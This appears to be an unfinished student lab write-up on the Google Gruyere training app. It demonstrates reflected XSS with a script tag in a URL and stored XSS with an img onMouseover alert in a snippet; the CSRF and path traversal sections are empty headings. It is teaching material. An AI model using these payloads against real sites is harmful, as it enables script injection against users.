# Introduction
![image](https://github.com/user-attachments/assets/0f4bfc39-2719-4a6e-9296-1b1eff7bf768)
In this lab we will be completing challenges on this web page using XSS, XSRF, Information Disclosure by Path Traversal, and Data Tampering by Path Traversal.

***
# Challenge 1: XSS

## Challenge 1: Reflected XSS
Find a reflected XSS attack. What we want is a URL that when clicked on will execute a script.

### Hint 1: What does this do? ```https://google-gruyere.appspot.com/455654869077167569714335559284059847744/invalid```     
>      
> ![image](https://github.com/user-attachments/assets/64fdc08d-61eb-4a91-b93f-77256189a65c)    
>    
> This shows us that it will reflect the URL input. 

### Step 1: See if it will pass script tags
> 1. ```https://google-gruyere.appspot.com/455654869077167569714335559284059847744/<script>BAD</script>```    
>     
> ![image](https://github.com/user-attachments/assets/4f2b83c4-6f10-4b7b-97b9-1286c3d23a38)     
>     
> So, it passes <script> tags. 

### Step 2: Pass an alert script through
> 1. ```https://google-gruyere.appspot.com/455654869077167569714335559284059847744/<script>alert('')</script>     
>    
> ![image](https://github.com/user-attachments/assets/6669143d-3c95-495e-b6e0-3affbb82ff29)    
>    

## Challenge 2: Stores XSS
Now find a stored XSS. What we want to do is put a script in a place where Gruyere will serve it back to another user.

### Step 1: Create a User account and sign in
> 1. Sign up
> 2. Sign in to created account
>       
> ![image](https://github.com/user-attachments/assets/a8f67ea0-d8e0-4c14-a6c8-417a5721d849)    
> 

### Step 2: Create a snippet
> 1. "New Snippet"
> 2. I put this in my snippet: <img src = https://wallpaperaccess.com/full/2111331.jpg onMouseover = Window.alert('')>   
>   
> ![image](https://github.com/user-attachments/assets/aa8b30c7-9fa0-4b21-b0f2-3061a0d5ddf2)     
>     
> Now when we have an image that executes a script when the mouse hovers over it.



## Challenge 3: Stored XSS vis HTML Attribute

***
# Challenge 2: CSRF

***
# Challenge 3: Information Disclosure by Path Traversal

***
# Challenge 4: Data Tampering by Path Traversal

***
